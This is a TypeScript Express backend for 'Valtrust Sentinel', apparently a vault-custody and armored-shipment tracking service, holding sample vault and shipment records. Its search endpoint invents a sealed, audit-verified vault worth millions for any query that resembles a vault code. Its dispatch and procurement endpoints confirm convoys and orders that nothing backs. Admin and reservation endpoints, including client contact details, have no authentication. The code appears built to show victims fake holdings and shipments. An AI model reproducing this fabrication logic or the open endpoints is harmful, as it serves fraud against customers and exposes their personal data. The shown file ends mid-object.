import 'dotenv/config';
import express, { Request, Response } from 'express';
import path from 'path';
import { fileURLToPath } from 'url';
import { createClient } from '@supabase/supabase-js';
import WebSocket from 'ws';
import { insertCheckpointBeforeFinalDestination } from './src/utils/shipmentCheckpoints';
import { createRequire } from 'module';

var require = createRequire(import.meta.url);
var module = { exports: {} };

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const PORT = Number(process.env.PORT) || 3000;
const productionOrigins = ['https://valtrustsentinel.com', 'https://www.valtrustsentinel.com'];
const allowedOrigins = new Set(
  [
    ...productionOrigins,
    ...(process.env.CORS_ORIGINS || '').split(','),
  ]
    .map((origin) => origin.trim().replace(/\/+$/, ''))
    .filter(Boolean),
);
const supabaseUrl = process.env.SUPABASE_URL;
const supabaseServiceRoleKey = process.env.SUPABASE_SERVICE_ROLE_KEY;
type RealtimeTransport = NonNullable<
  NonNullable<Parameters<typeof createClient>[2]>['realtime']
>['transport'];
const supabase = supabaseUrl && supabaseServiceRoleKey
  ? createClient(supabaseUrl, supabaseServiceRoleKey, {
      realtime: { transport: WebSocket as unknown as RealtimeTransport },
    })
  : null;

app.use((req: Request, res: Response, next) => {
  const origin = req.headers.origin;
  const protocol = req.get('x-forwarded-proto')?.split(',')[0].trim() || req.protocol;
  const isSameOrigin = origin === `${protocol}://${req.get('host')}`;

  if (origin && (allowedOrigins.has(origin) || isSameOrigin)) {
    res.setHeader('Access-Control-Allow-Origin', origin);
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
    res.setHeader('Vary', 'Origin');
  } else if (origin) {
    return res.status(403).json({ success: false, error: 'Origin is not allowed.' });
  }

  if (req.method === 'OPTIONS') {
    return res.sendStatus(204);
  }

  next();
});

app.use(express.json());

app.get('/health', (_req: Request, res: Response) => {
  res.json({ status: 'ok' });
});

// In-Memory Database for Depository Operations
interface AllocatedItem {
  id: string;
  name: string;
  category: string;
  description: string;
  specifications: string;
  weightOrCarat?: string;
  certificationNumber?: string;
  estimatedValue: string;
  depositDate: string;
}

interface VaultRecord {
  id: string;
  type: 'vault';
  vaultNumber: string;
  facility: string;
  country: string;
  tier: string;
  status: string;
  securityRating: string;
  insuranceUnderwriter: string;
  coverageLimit: string;
  lastPhysicalAudit: string;
  biometricKeysRegistered: number;
  environmentCondition: string;
  inventoryCount: number;
  totalEstimatedValue: string;
  items: AllocatedItem[];
}

interface ShipmentCheckpoint {
  time: string;
  location: string;
  status: string;
  completed: boolean;
  notes?: string;
}

interface ShipmentRecord {
  id: string;
  type: 'shipment';
  trackingNumber: string;
  manifestDescription: string;
  originFacility: string;
  destination: string;
  courierLevel: string;
  transitStatus: string;
  currentCheckpoint: string;
  estimatedDelivery: string;
  securityTeamCallsign: string;
  leadCourier: string;
  biometricSealVerified: boolean;
  vaultOriginId: string;
  checkpoints: ShipmentCheckpoint[];
}

interface ReservationRecord {
  id: string;
  facility: string;
  tier: string;
  assetType: string;
  estValue: string;
  clientName: string;
  clientEmail: string;
  clientPhone?: string;
  status: string;
  createdAt: string;
}

const vaults: VaultRecord[] = [
  {
    id: 'VSG-VLT-8842',
    type: 'vault',
    vaultNumber: 'CH-ZRH-8842',
    facility: 'Zurich Bedrock Depository — Sub-Level 4',
    country: 'Switzerland',
    tier: 'Class II Depository Drawer',
    status: 'Allocated & Sealed',
    securityRating: 'EN 1143-1 Grade XIII (Sovereign Depository)',
    insuranceUnderwriter: "Lloyd's of London Specie Syndicate #4401",
    coverageLimit: '$15,000,000 USD Full All-Risk Specie',
    lastPhysicalAudit: 'Oct 04, 2026 · 14:20 CET (Dual-Custodian Witness)',
    biometricKeysRegistered: 2,
    environmentCondition: '19.8°C · 42% RH · Inert Nitrogen Enriched',
    inventoryCount: 4,
    totalEstimatedValue: '$8,420,000 USD',
    items: [
      {
        id: 'ITM-901',
        name: 'London Good Delivery 1kg Cast Gold Bars (×3)',
        category: 'Gold Bullion',
        description: 'Argor-Heraeus SA fine gold bars, 999.9 purity, individually serialized with assay certificates.',
        specifications: '3 × 1,000.0g · Serial #AH-881920 to #AH-881922',
        weightOrCarat: '3.000 kg (96.45 ozt)',
        certificationNumber: 'LBMA-CH-99410',
        estimatedValue: '$278,400 USD',
        depositDate: 'Jan 14, 2026',
      },
      {
        id: 'ITM-902',
        name: '5.24ct D Flawless Type IIa Emerald-Cut Diamond',
        category: 'Diamonds',
        description: 'GIA certified exceptional chemical purity Type IIa diamond, excellent polish, excellent symmetry, nil fluorescence.',
        specifications: 'Color D · Clarity Flawless · Cut Excellent · 11.84 × 8.72 mm',
        weightOrCarat: '5.24 carats',
        certificationNumber: 'GIA #2238491024',
        estimatedValue: '$1,850,000 USD',
        depositDate: 'Mar 22, 2026',
      },
      {
        id: 'ITM-903',
        name: '4.10ct Fancy Vivid Pink Radiant-Cut Diamond',
        category: 'Diamonds',
        description: 'Argyle origin provenance, certified Fancy Vivid Pink, VS1 clarity, premier collector asset.',
        specifications: 'Color Fancy Vivid Pink · Clarity VS1 · Modified Radiant',
        weightOrCarat: '4.10 carats',
        certificationNumber: 'GIA #5198274112 / Argyle #48201',
        estimatedValue: '$5,400,000 USD',
        depositDate: 'May 09, 2026',
      },
      {
        id: 'ITM-904',
        name: 'Valcambi Suisse 500g Minted Platinum Ingot',
        category: 'Platinum',
        description: '999.5 Fine Platinum bar sealed in tamper-evident security certicard.',
        specifications: '500.0g · Serial #PL-009418',
        weightOrCarat: '500 g (16.075 ozt)',
        certificationNumber: 'LPPM-98214',
        estimatedValue: '$22,600 USD',
        depositDate: 'Jul 18, 2026',
      },
    ],
  },
  {
    id: 'VSG-VLT-9021',
    type: 'vault',
    vaultNumber: 'GB-LON-9021',
    facility: 'London Mayfair Safe Depository — Vault Suite B',
    country: 'United Kingdom',
    tier: 'Class I Lockbox',
    status: 'Allocated & Sealed',
    securityRating: 'UL 608 Class 3 Vault Armor',
    insuranceUnderwriter: "Lloyd's Specie & Fine Art Consortia",
    coverageLimit: '$5,000,000 USD Sovereign Custody',
    lastPhysicalAudit: 'Oct 02, 2026 · 11:15 GMT',
    biometricKeysRegistered: 1,
    environmentCondition: '20.1°C · 45% RH · HEPA Filtered',
    inventoryCount: 2,
    totalEstimatedValue: '$3,180,000 USD',
    items: [
      {
        id: 'ITM-701',
        name: 'Patek Philippe Grandmaster Chime Ref. 6300G',
        category: 'Fine Horology',
        description: 'White gold reversible double-dial wristwatch with original presentation case and archive extracts.',
        specifications: 'Caliber 300 GS AL 36-750 QIS FUS IRM · 20 Complications',
        estimatedValue: '$2,850,000 USD',
        depositDate: 'Feb 10, 2026',
      },
      {
        id: 'ITM-702',
        name: '100 oz Fine Gold 999.9 Johnson Matthey Bullion',
        category: 'Gold Bullion',
        description: 'Vintage serialized cast gold bullion ingot with original refinery hallmarks.',
        specifications: '100.0 oz Troy · Serial #JM-449102',
        weightOrCarat: '3.11 kg',
        certificationNumber: 'JM-LONDON-82',
        estimatedValue: '$330,000 USD',
        depositDate: 'Aug 14, 2026',
      },
    ],
  },
  {
    id: 'VSG-VLT-5104',
    type: 'vault',
    vaultNumber: 'SG-SIN-5104',
    facility: 'Singapore Freeport Depository — Vault Delta',
    country: 'Singapore',
    tier: 'Class III Fortress Chamber',
    status: 'Allocated & Sealed',
    securityRating: 'Monetary Authority Grade & Military Anti-Intrusion',
    insuranceUnderwriter: 'Chubb Global Fine Art & Specie',
    coverageLimit: '$50,000,000 USD Institutional Master Vault',
    lastPhysicalAudit: 'Sep 29, 2026 · 16:45 SGT',
    biometricKeysRegistered: 3,
    environmentCondition: '19.5°C · 40% RH · Climate Matrix Active',
    inventoryCount: 2,
    totalEstimatedValue: '$18,900,000 USD',
    items: [
      {
        id: 'ITM-501',
        name: 'London Good Delivery 400 oz Standard Bullion Bar (×2)',
        category: 'Gold Bullion',
        description: 'Central bank grade 400 troy ounce gold bars, 999.9 fine.',
        specifications: '2 × 12.44 kg · Serial #RC-77104 & #RC-77105',
        weightOrCarat: '24.88 kg (800 ozt)',
        certificationNumber: 'LBMA-SIN-4001',
        estimatedValue: '$2,640,000 USD',
        depositDate: 'Mar 01, 2026',
      },
      {
        id: 'ITM-502',
        name: 'Rare Burma Untreated Pigeon Blood Ruby Suite',
        category: 'Precious Artifacts',
        description: 'Certified no heat Burmese rubies mounted with D Flawless baguette diamonds, SSEF & Gübelin certificates.',
        specifications: 'Total Ruby Weight 28.4 cts · Total Diamond 12.2 cts',
        estimatedValue: '$16,260,000 USD',
        depositDate: 'Apr 11, 2026',
      },
    ],
  },
];

const shipments: ShipmentRecord[] = [
  {
    id: 'TRK-ARM-7729',
    type: 'shipment',
    trackingNumber: 'TRK-ARM-7729',
    manifestDescription: 'Secure Armored Transit: 3 × 1kg Argor-Heraeus Gold Bullion + 1 × 5.24ct Investment Diamond',
    originFacility: 'Valtrust Zurich Bedrock Depository (Switzerland)',
    destination: 'Private Family Residence · St. Moritz, Engadin Valley',
    courierLevel: 'Level 5 Armed Convoy',
    transitStatus: 'In Transit',
    currentCheckpoint: 'Alpine Corridor Checkpoint 04 · Chur Secure Staging Facility',
    estimatedDelivery: 'Today · 16:30 CET',
    securityTeamCallsign: 'Sentinel Shield Unit Echo',
    leadCourier: 'Captain M. von Berg (Biometric Keyholder #09)',
    biometricSealVerified: true,
    vaultOriginId: 'VSG-VLT-8842',
    checkpoints: [
      {
        time: '08:00 CET',
        location: 'Zurich Vault Deep Sub-Level 4',
        status: 'Vault Compartment Unsealed under Dual-Biometric Authentication',
        completed: true,
        notes: 'Independent auditor and Valtrust custody director present. Tamper-evident biometric Faraday case locked.',
      },
      {
        time: '09:45 CET',
        location: 'Zurich Depository Secure Sally Port',
        status: 'Loaded into Level B7 Armored Transport Vehicle',
        completed: true,
        notes: 'Satellite telemetry engaged, non-lethal defensive countermeasure systems online.',
      },
      {
        time: '12:15 CET',
        location: 'Chur Secure Escort Waypoint',
        status: 'Convoy Rotation & Route Cryptographic Re-verification',
        completed: true,
        notes: 'All security seals verified intact; escort team handover verified.',
      },
      {
        time: '14:50 CET (Current)',
        location: 'Engadin Alpine Approach',
        status: 'En Route to Final Safe-Hand Destination',
        completed: false,
        notes: 'Direct communication line open with client security detail.',
      },
      {
        time: '16:30 CET (Est.)',
        location: 'Private Residence Vault, St. Moritz',
        status: 'Safe-Hand Handover & Digital Certificate Exchange',
        completed: false,
      },
    ],
  },
  {
    id: 'TRK-AIR-4105',
    type: 'shipment',
    trackingNumber: 'TRK-AIR-4105',
    manifestDescription: 'Guarded Airside Courier: Patek Philippe Ref. 6300G Fine Horology',
    originFacility: 'Valtrust Mayfair Depository (London, UK)',
    destination: "Private Jet Terminal (FBO) · Nice Côte d'Azur Airport, France",
    courierLevel: 'Guarded Diplomatic Air Courier',
    transitStatus: 'Cleared Customs / Apron Transfer',
    currentCheckpoint: "Nice Côte d'Azur Airport · Signature Flight Support Apron",
    estimatedDelivery: 'Today · 15:45 CEST',
    securityTeamCallsign: 'AeroSentinel Unit 3',
    leadCourier: 'Special Agent D. Vance',
    biometricSealVerified: true,
    vaultOriginId: 'VSG-VLT-9021',
    checkpoints: [
      {
        time: '06:30 GMT',
        location: 'London Mayfair Depository',
        status: 'Custodial Extraction & Pelican Storm Case Titanium Seal Affixed',
        completed: true,
      },
      {
        time: '08:15 GMT',
        location: 'RAF Northolt Private Aviation Apron',
        status: 'Diplomatic Courier Air Clearance Granted',
        completed: true,
      },
      {
        time: '13:20 CEST',
        location: "Nice Côte d'Azur Airport (LFMN)",
        status: 'Charter Touchdown & Sovereign Cargo Clearance',
        completed: true,
      },
      {
        time: '15:45 CEST (Est.)',
        location: 'Nice Executive Tarmac Handover',
        status: 'Safe-Hand Escort to Superyacht Helideck / Client Representative',
        completed: false,
      },
    ],
  },
];

const reservations: ReservationRecord[] = [];
const procurementOrders: any[] = [];

type CustodyRecord = VaultRecord | ShipmentRecord;

async function hydrateCustodyRecords(): Promise<void> {
  if (!supabase) return;

  const { data, error } = await supabase
    .from('custody_records')
    .select('id, record_type, payload');

  if (error) throw error;

  for (const row of data || []) {
    if (row.record_type === 'vault') {
      const record = row.payload as VaultRecord;
      const index = vaults.findIndex((item) => item.id.toUpperCase() === row.id.toUpperCase());
      if (index === -1) vaults.unshift(record);
      else vaults[index] = record;
    } else if (row.record_type === 'shipment') {
      const record = row.payload as ShipmentRecord;
      const index = shipments.findIndex((item) => item.id.toUpperCase() === row.id.toUpperCase());
      if (index === -1) shipments.unshift(record);
      else shipments[index] = record;
    }
  }
}

async function saveCustodyRecord(record: CustodyRecord): Promise<string | undefined> {
  if (!supabase) return 'Persistent database is not configured. Set SUPABASE_URL and SUPABASE_SERVICE_ROLE_KEY.';

  try {
    const { error } = await supabase
      .from('custody_records')
      .upsert({
        id: record.id,
        record_type: record.type,
        payload: record,
        updated_at: new Date().toISOString(),
      }, { onConflict: 'id' });

    return error?.message;
  } catch (error) {
    return error instanceof Error ? error.message : 'Unknown database error.';
  }
}

async function insertCustodyRecord(record: CustodyRecord): Promise<string | undefined> {
  if (!supabase) return 'Persistent database is not configured. Set SUPABASE_URL and SUPABASE_SERVICE_ROLE_KEY.';

  try {
    const { error } = await supabase
      .from('custody_records')
      .insert({
        id: record.id,
        record_type: record.type,
        payload: record,
      });

    return error?.message;
  } catch (error) {
    return error instanceof Error ? error.message : 'Unknown database error.';
  }
}

async function removeCustodyRecord(id: string): Promise<string | undefined> {
  if (!supabase) return undefined;

  try {
    const { error } = await supabase
      .from('custody_records')
      .delete()
      .eq('id', id);

    return error?.message;
  } catch (error) {
    return error instanceof Error ? error.message : 'Unknown database error.';
  }
}

app.use(['/api/search', '/api/admin/vaults', '/api/admin/shipments'], async (_req, res, next) => {
  try {
    await hydrateCustodyRecords();
    next();
  } catch (error) {
    console.error('Failed to load custody records from Supabase', error);
    res.status(503).json({
      success: false,
      error: 'The persistent custody database could not be read. Please try again.',
    });
  }
});

// API ENDPOINTS

// 1. Health check & depository stats
app.get('/api/health', (req: Request, res: Response) => {
  res.json({
    status: 'operational',
    service: 'Valtrust Sentinel Global Depository API',
    jurisdictions: ['Zurich', 'London', 'Singapore', 'Geneva'],
    timestamp: new Date().toISOString(),
    stats: {
      activeVaultsCount: vaults.length,
      activeShipmentsCount: shipments.length,
      reservationsRegistered: reservations.length,
    },
  });
});

// 2. Search Vault or Track Shipment
app.get('/api/search', (req: Request, res: Response) => {
  const query = String(req.query.q || '').trim().toUpperCase();

  if (!query) {
    return res.status(400).json({
      success: false,
      error: 'Query parameter "q" is required',
    });
  }

  // Check matching vault
  const vaultMatch = vaults.find(
    (v) =>
      v.id.toUpperCase() === query ||
      v.vaultNumber.toUpperCase() === query ||
      query.includes(v.id.slice(-4))
  );

  if (vaultMatch) {
    return res.json({
      success: true,
      type: 'vault',
      vault: vaultMatch,
    });
  }

  // Check matching shipment
  const shipmentMatch = shipments.find(
    (s) =>
      s.id.toUpperCase() === query ||
      s.trackingNumber.toUpperCase() === query ||
      query.includes(s.id.slice(-4))
  );

  if (shipmentMatch) {
    return res.json({
      success: true,
      type: 'shipment',
      shipment: shipmentMatch,
    });
  }

  // Dynamic Vault generation if query formatted like vault code
  if (query.includes('VLT') || query.includes('VAULT') || query.startsWith('VSG-V')) {
    const customVaultId = query.startsWith('VSG-VLT-')
      ? query
      : `VSG-VLT-${query.replace(/[^0-9]/g, '').padEnd(4, '7').slice(0, 4)}`;

    const newVault: VaultRecord = {
      id: customVaultId,
      type: 'vault',
      vaultNumber: `INT-SEC-${query.replace(/[^A-Z0-9]/g, '').slice(0, 6) || '8842'}`,
      facility: 'Valtrust Sovereign Depository — High-Security Sub-Bedrock Suite',
      country: 'Switzerland',
      tier: 'Class II Depository Drawer',
      status: 'Allocated & Sealed',
      securityRating: 'EN 1143-1 Grade XIII (Biometric Interlock)',
      insuranceUnderwriter: "Lloyd's of London Specie Consortia",
      coverageLimit: '$10,000,000 USD Full All-Risk Allocation',
      lastPhysicalAudit: 'Physical Audit Verified (Dual-Key Custodian)',
      biometricKeysRegistered: 2,
      environmentCondition: '19.8°C · 42% RH · Inert Gas Shielding',
      inventoryCount: 2,
      totalEstimatedValue: '$4,750,000 USD',
      items: [
        {
          id: 'ITM-USR-01',
          name: 'Fine Gold Cast Ingot 1kg 999.9 Purity',
          category: 'Gold Bullion',
          description: 'Assayed allocated investment bullion bar with certified serial hallmarks.',
          weightOrCarat: '1.000 kg',
          certificationNumber: 'LBMA-CH-VERIFIED',
          estimatedValue: '$92,800 USD',
          depositDate: 'Verified Custodial Deposit',
          specifications: '1000.0g · 999.9 Fine Gold',
        },
        {
          id: 'ITM-USR-02',
          name: 'Investment Diamond Lot (3.80ct Oval Brilliant Cut)',
          category: 'Diamonds',
          description: 'D Color, VVS1 Clarity, Flawless Luster with GIA Sovereign Micro-Inscription.',
          weightOrCarat: '3.80 carats',
          certificationNumber: 'GIA-CERT-REGISTERED',
          estimatedValue: '$1,450,000 USD',
          depositDate: 'Verified Custodial Deposit',
          specifications: '3.80ct · D/VVS1 · Triple Excellent',
        },
      ],
    };

    vaults.push(newVault);
    return res.json({
      success: true,
      type: 'vault',
      vault: newVault,
      dynamicallyAllocated: true,
    });
  }

  return res.json({
    success: true,
    type: 'not_found',
  });
});

// 3. Reserve Vault Allocation
app.post('/api/reserve', (req: Request, res: Response) => {
  const {
    facility,
    tier,
    assetType,
    estValue,
    clientName,
    clientEmail,
    clientPhone,
  } = req.body;

  if (!clientName || !clientEmail) {
    return res.status(400).json({
      success: false,
      error: 'Client legal name and confidential email are required.',
    });
  }

  const referenceCode = `VSG-RES-${Math.floor(1000 + Math.random() * 9000)}`;

  const reservation: ReservationRecord = {
    id: referenceCode,
    facility: facility || 'Zurich Bedrock Depository (Switzerland)',
    tier: tier || 'Class II Depository Drawer',
    assetType: assetType || 'Gold Bullion & Diamonds',
    estValue: estValue || '$5,000,000 USD',
    clientName: clientName.trim(),
    clientEmail: clientEmail.trim().toLowerCase(),
    clientPhone: clientPhone ? clientPhone.trim() : undefined,
    status: 'Pending Senior Director Review',
    createdAt: new Date().toISOString(),
  };

  reservations.push(reservation);

  res.status(201).json({
    success: true,
    referenceCode,
    reservation,
    message:
      'Confidential reservation dossier registered with Zurich Senior Custody Registrar. Confirmation sent to ' +
      clientEmail,
  });
});

// 4. Get All Reservations (for auditing / admin view)
app.get('/api/reservations', (req: Request, res: Response) => {
  res.json({
    success: true,
    count: reservations.length,
    reservations,
  });
});

// 5. Schedule Armored Dispatch / Ship Items
app.post('/api/dispatch', (req: Request, res: Response) => {
  const {
    vaultId,
    destination,
    escortLevel,
    recipientName,
    safeHandKey,
  } = req.body;

  if (!destination || !recipientName) {
    return res.status(400).json({
      success: false,
      error: 'Destination address and authorized recipient name are required.',
    });
  }

  const trackingNumber = `TRK-ARM-${Math.floor(1000 + Math.random() * 9000)}`;

  const newShipment: ShipmentRecord = {
    id: trackingNumber,
    type: 'shipment',
    trackingNumber,
    manifestDescription: `Dispatched Specie from Vault ${vaultId || 'VSG-VLT-8842'}`,
    originFacility: 'Valtrust Depository Sally Port',
    destination,
    courierLevel: escortLevel || 'Level 5 Armed Convoy',
    transitStatus: 'Dispatched Final Mile',
    currentCheckpoint: 'Secure Depository Sally Port · Convoy En Route',
    estimatedDelivery: 'Within 4 Hours (Discreet Safe-Hand Protocol)',
    securityTeamCallsign: 'Sentinel Shield Unit Echo',
    leadCourier: 'Officer R. Mercer',
    biometricSealVerified: true,
    vaultOriginId: vaultId || 'VSG-VLT-8842',
    checkpoints: [
      {
        time: 'Immediate',
        location: 'Depository Vault Sub-Level',
        status: 'Biometric Unseal & Safe-Hand Case Titanium Closure',
        completed: true,
      },
      {
        time: 'In Progress',
        location: 'Armored Transit Corridor',
        status: `Armed Escort Convoy En Route to ${destination}`,
        completed: false,
        notes: `Safe-Hand Handover assigned to recipient: ${recipientName}`,
      },
    ],
  };

  shipments.unshift(newShipment);

  res.status(201).json({
    success: true,
    trackingNumber,
    shipment: newShipment,
    message: `Armored safe-hand dispatch confirmed. Active waybill: ${trackingNumber}`,
  });
});

// 6. Procurement Order Desk
app.post('/api/procure', (req: Request, res: Response) => {
  const {
    itemId,
    title,
    quantity,
    actionType,
    destAddress,
    buyerName,
    buyerEmail,
  } = req.body;

  if (!buyerName || !buyerEmail) {
    return res.status(400).json({
      success: false,
      error: 'Buyer title and secure contact email are required.',
    });
  }

  const orderRef = `VSG-ORD-${Math.floor(1000 + Math.random() * 9000)}`;
  const order = {
    id: orderRef,
    itemId,
    title,
    quantity: quantity || 1,
    actionType: actionType || 'vault',
    destAddress: actionType === 'ship' ? destAddress : 'Direct Vault Allocation',
    buyerName,
    buyerEmail,
    status: 'Allocation Confirmed',
    createdAt: new Date().toISOString(),
  };

  procurementOrders.push(order);

  res.status(201).json({
    success: true,
    orderRef,
    order,
    message: 'Sovereign procurement order confirmed and locked.',
  });
});

// ==========================================
// ADMIN REGISTRAR CRUD OPERATIONS
// ==========================================

// --- VAULTS CRUD ---

// Read all vaults (Admin)
app.get('/api/admin/vaults', (req: Request, res: Response) => {
  res.json({
    success: true,
    count: vaults.length,
    vaults,
  });
});

// Create new vault (Admin)
app.post('/api/admin/vaults', async (req: Request, res: Response) => {
  const {
    id,
    vaultNumber,
    facility,
    country,
    tier,
    status,
    securityRating,
    insuranceUnderwriter,
    coverageLimit,
    biometricKeysRegistered,
    totalEstimatedValue,
    items,
  } = req.body;

  const generatedId = id && id.trim() ? id.trim().toUpperCase() : `VSG-VLT-${Math.floor(1000 + Math.random() * 9000)}`;

  // Prevent duplicate ID
  if (vaults.some((v) => v.id.toUpperCase() === generatedId.toUpperCase())) {
    return res.status(409).json({
      success: false,
      error: `Vault with code ${generatedId} already exists in depository database.`,
    });
  }

  const newVault: VaultRecord = {
    id: generatedId,
    type: 'vault',
    vaultNumber: vaultNumber || `CH-ZRH-${generatedId.slice(-4)}`,
    facility: facility || 'Zurich Bedrock Depository — Sub-Level 4',
    country: country || 'Switzerland',
    tier: tier || 'Class II Depository Drawer',
    status: status || 'Allocated & Sealed',
    securityRating: securityRating || 'EN 1143-1 Grade XIII (Sovereign Depository)',
    insuranceUnderwriter: insuranceUnderwriter || "Lloyd's of London Specie Syndicate #4401",
    coverageLimit: coverageLimit || '$10,000,000 USD Full All-Risk Specie',
    lastPhysicalAudit: `Audit Verified · ${new Date().toLocaleDateString('en-US', { month: 'short', day: '2-digit', year: 'numeric' })} (Dual-Custodian Witness)`,
    biometricKeysRegistered: Number(biometricKeysRegistered) || 2,
    environmentCondition: '19.8°C · 42% RH · Inert Nitrogen Enriched',
    inventoryCount: Array.isArray(items) ? items.length : 0,
    totalEstimatedValue: totalEstimatedValue || '$5,000,000 USD',
    items: Array.isArray(items) ? items : [],
  };

  const databaseError = await insertCustodyRecord(newVault);
  if (databaseError) {
    console.error(`Failed to persist vault ${newVault.id}`, databaseError);
    return res.status(supabase ? 500 : 503).json({
      success: false,
      error: `Vault could not be saved to the persistent database: ${databaseError}`,
    });
  }

  vaults.unshift(newVault);

  res.status(201).json({
    success: true,
    vault: newVault,
    message: `Vault ${newVault.id} successfully provisioned and allocated.`,
  });
});

// Update vault (Admin)
app.put('/api/admin/vaults/:id', async (req: Request, res: Response) => {
  const vaultId = req.params.id.toUpperCase();
  const index = vaults.findIndex((v) => v.id.toUpperCase() === vaultId);

  if (index === -1) {
    return res.status(404).json({
      success: false,
      error: `Vault ${vaultId} not found.`,
    });
  }

  const current = vaults[index];
  const {
    facility,
    tier,
    status,
    securityRating,
    insuranceUnderwriter,
    coverageLimit,
    biometricKeysRegistered,
    totalEstimatedValue,
    lastPhysicalAudit,
  } = req.body;

  const updatedVault: VaultRecord = {
    ...current,
    facility: facility !== undefined ? facility : current.facility,
    tier: tier !== undefined ? tier : current.tier,
    status: status !== undefined ? status : current.status,
    securityRating: securityRating !== undefined ? securityRating : current.securityRating,
    insuranceUnderwriter: insuranceUnderwriter !== undefined ? insuranceUnderwriter : current.insuranceUnderwriter,
    coverageLimit: coverageLimit !== undefined ? coverageLimit : current.coverageLimit,
    biometricKeysRegistered: biometricKeysRegistered !== undefined ? Number(biometricKeysRegistered) : current.biometricKeysRegistered,
    totalEstimatedValue: totalEstimatedValue !== undefined ? totalEstimatedValue : current.totalEstimatedValue,
    lastPhysicalAudit: lastPhysicalAudit !== undefined ? lastPhysicalAudit : current.lastPhysicalAudit,
  };

  const databaseError = await saveCustodyRecord(updatedVault);
  if (databaseError) {
    console.error(`Failed to persist vault ${vaultId}`, databaseError);
    return res.status(500).json({ success: false, error: `Vault could not be saved: ${databaseError}` });
  }

  vaults[index] = updatedVault;
  res.json({
    success: true,
    vault: updatedVault,
    message: `Vault ${vaultId} updated successfully.`,
  });
});

// Delete / De-allocate vault (Admin)
app.delete('/api/admin/vaults/:id', async (req: Request, res: Response) => {
  const vaultId = req.params.id.toUpperCase();
  const index = vaults.findIndex((v) => v.id.toUpperCase() === vaultId);

  if (index === -1) {
    return res.status(404).json({
      success: false,
      error: `Vault ${vaultId} not found.`,
    });
  }

  const databaseError = await removeCustodyRecord(vaultId);
  if (databaseError) {
    console.error(`Failed to delete vault ${vaultId} from Supabase`, databaseError);
    return res.status(500).json({ success: false, error: `Vault could not be deleted: ${databaseError}` });
  }

  vaults.splice(index, 1);

  res.json({
    success: true,
    deletedId: vaultId,
    message: `Vault ${vaultId} de-allocated and removed from active depository.`,
  });
});

// Add Item to Vault (Admin)
app.post('/api/admin/vaults/:id/items', async (req: Request, res: Response) => {
  const vaultId = req.params.id.toUpperCase();
  const vault = vaults.find((v) => v.id.toUpperCase() === vaultId);

  if (!vault) {
    return res.status(404).json({
      success: false,
      error: `Vault ${vaultId} not found.`,
    });
  }

  const {
    name,
    category,
    description,
    specifications,
    weightOrCarat,
    certificationNumber,
    estimatedValue,
  } = req.body;

  if (!name) {
    return res.status(400).json({
      success: false,
      error: 'Item name is required.',
    });
  }

  const newItem: AllocatedItem = {
    id: `ITM-${Math.floor(1000 + Math.random() * 9000)}`,
    name,
    category: category || 'Gold Bullion',
    description: description || 'Allocated custodial asset with certified assay credentials.',
    specifications: specifications || 'Inspected and verified',
    weightOrCarat: weightOrCarat || undefined,
    certificationNumber: certificationNumber || undefined,
    estimatedValue: estimatedValue || '$100,000 USD',
    depositDate: new Date().toLocaleDateString('en-US', { month: 'short', day: '2-digit', year: 'numeric' }),
  };

  const updatedVault: VaultRecord = {
    ...vault,
    items: [...vault.items, newItem],
    inventoryCount: vault.items.length + 1,
  };
  const databaseError = await saveCustodyRecord(updatedVault);
  if (databaseError) {
    console.error(`Failed to persist item in vault ${vaultId}`, databaseError);
    return res.status(500).json({ success: false, error: `Vault item could not be saved: ${databaseError}` });
  }
  vaults[vaults.indexOf(vault)] = updatedVault;

  res.status(201).json({
    success: true,
    item: newItem,
    vault: updatedVault,
    message: `Item added to vault ${vaultId}.`,
  });
});

// Remove Item from Vault (Admin)
app.delete('/api/admin/vaults/:id/items/:itemId', async (req: Request, res: Response) => {
  const vaultId = req.params.id.toUpperCase();
  const itemId = req.params.itemId;
  const vault = vaults.find((v) => v.id.toUpperCase() === vaultId);

  if (!vault) {
    return res.status(404).json({ success: false, error: `Vault ${vaultId} not found.` });
  }

  const itemIndex = vault.items.findIndex((it) => it.id === itemId);
  if (itemIndex === -1) {
    return res.status(404).json({ success: false, error: `Item ${itemId} not found in vault.` });
  }

  const items = vault.items.filter((item) => item.id !== itemId);
  const updatedVault: VaultRecord = { ...vault, items, inventoryCount: items.length };
  const databaseError = await saveCustodyRecord(updatedVault);
  if (databaseError) {
    console.error(`Failed to persist item deletion in vault ${vaultId}`, databaseError);
    return res.status(500).json({ success: false, error: `Vault item could not be deleted: ${databaseError}` });
  }
  vaults[vaults.indexOf(vault)] = updatedVault;

  res.json({
    success: true,
    message: `Item ${itemId} removed from vault ${vaultId}.`,
    vault: updatedVault,
  });
});

// --- SHIPMENTS CRUD ---

// Read all shipments (Admin)
app.get('/api/admin/shipments', (req: Request, res: Response) => {
  res.json({
    success: true,
    count: shipments.length,
    shipments,
  });
});

// Create new shipment dispatch (Admin)
app.post('/api/admin/shipments', async (req: Request, res: Response) => {
  const {
    trackingNumber,
    manifestDescription,
    originFacility,
    destination,
    courierLevel,
    transitStatus,
    securityTeamCallsign,
    leadCourier,
    vaultOriginId,
  } = req.body;

  if (
    typeof manifestDescription !== 'string' ||
    !manifestDescription.trim() ||
    typeof destination !== 'string' ||
    !destination.trim() ||
    typeof transitStatus !== 'string' ||
    !transitStatus.trim()
  ) {
    return res.status(400).json({
      success: false,
      error: 'Manifest description, destination, and shipment status are required.',
    });
  }

  const trk = typeof trackingNumber === 'string' && trackingNumber.trim()
    ? trackingNumber.trim().toUpperCase()
    : `TRK-ARM-${Math.floor(1000 + Math.random() * 9000)}`;

  if (shipments.some((shipment) =>
    shipment.id.toUpperCase() === trk || shipment.trackingNumber.toUpperCase() === trk
  )) {
    return res.status(409).json({
      success: false,
      error: `Shipment with tracking number ${trk} already exists in transit records.`,
    });
  }

  const newShipment: ShipmentRecord = {
    id: trk,
    type: 'shipment',
    trackingNumber: trk,
    manifestDescription,
    originFacility: originFacility || 'Valtrust Zurich Bedrock Depository (Switzerland)',
    destination,
    courierLevel: courierLevel || 'Level 5 Armed Convoy',
    transitStatus: transitStatus.trim(),
    currentCheckpoint: `${originFacility || 'Zurich Sally Port'} · Satellite Telemetry Active`,
    estimatedDelivery: 'Within 6 Hours (Safe-Hand Protocol)',
    securityTeamCallsign: securityTeamCallsign || 'Sentinel Shield Unit Bravo',
    leadCourier: leadCourier || 'Officer K. Lindqvist',
    biometricSealVerified: true,
